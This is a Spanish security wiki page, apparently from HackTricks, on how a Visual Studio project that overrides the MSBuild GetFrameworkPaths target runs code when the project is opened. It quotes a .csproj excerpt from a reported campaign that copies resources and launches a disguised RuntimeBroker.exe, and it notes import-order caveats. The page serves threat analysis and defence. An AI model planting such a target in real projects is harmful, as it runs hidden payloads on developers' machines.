# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Ejecución de MSBuild en tiempo de diseño de proyectos de Visual Studio

{{#include ../banners/hacktricks-training.md}}

Abrir un proyecto de C# en Visual Studio no es una lectura pasiva. Su compilación en tiempo de diseño invoca objetivos de MSBuild con nombre para inicializar IntelliSense, las referencias y la depuración **antes** de que el desarrollador seleccione Compilar o Ejecutar. `GetFrameworkPaths` es uno de esos objetivos. Un proyecto que lo redefine puede convertir la carga del proyecto en ejecución de código en el contexto del usuario, sin necesidad de hacer clic en una carga útil aparte.<sup>[[1]](#references)[[2]](#references)</sup>

El proyecto descrito declaraba archivos de recursos y, luego, utilizaba `MakeDir`, `Copy` y `Exec` dentro de su objetivo de reemplazo para preparar e iniciar una carga útil ubicada junto a él. Este extracto reducido conserva la ruta de ejecución que se muestra en la Figura 6 de la fuente; debe estar dentro de un `.csproj`, no en un archivo XML independiente.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**El orden de importación importa:** MSBuild usa la *última* definición de un destino. No se garantiza que un destino escrito en un archivo de proyecto reemplace al destino de Microsoft si una importación posterior lo vuelve a definir. Los proyectos de estilo SDK que usan `<Project Sdk="...">` importan implícitamente los destinos del SDK después del cuerpo del proyecto, así que inspecciona el orden de importación evaluado en lugar de asumir que esta sobreescritura exacta funciona en todos los proyectos. `MSBuild.exe -preprocess:expanded.xml project.csproj` expande las importaciones sin compilar el proyecto y puede ayudar a localizar la definición efectiva del destino.<sup>[[3]](#references)[[4]](#references)</sup>

Esta es una superficie de ejecución de proyectos de desarrollo, no una instalación de extensión VSIX ni, por sí sola, una escalada de privilegios. Si el ejecutable preparado usa un `.exe.config` adyacente malicioso o una DLL, continúa con [secuestro de AppDomainManager y carga lateral de DLL](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Unit 42 - La campaña Blinder Tunnel apunta a la infraestructura iraquí](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Integración con Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Destinos de MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Referencia de la línea de comandos de MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
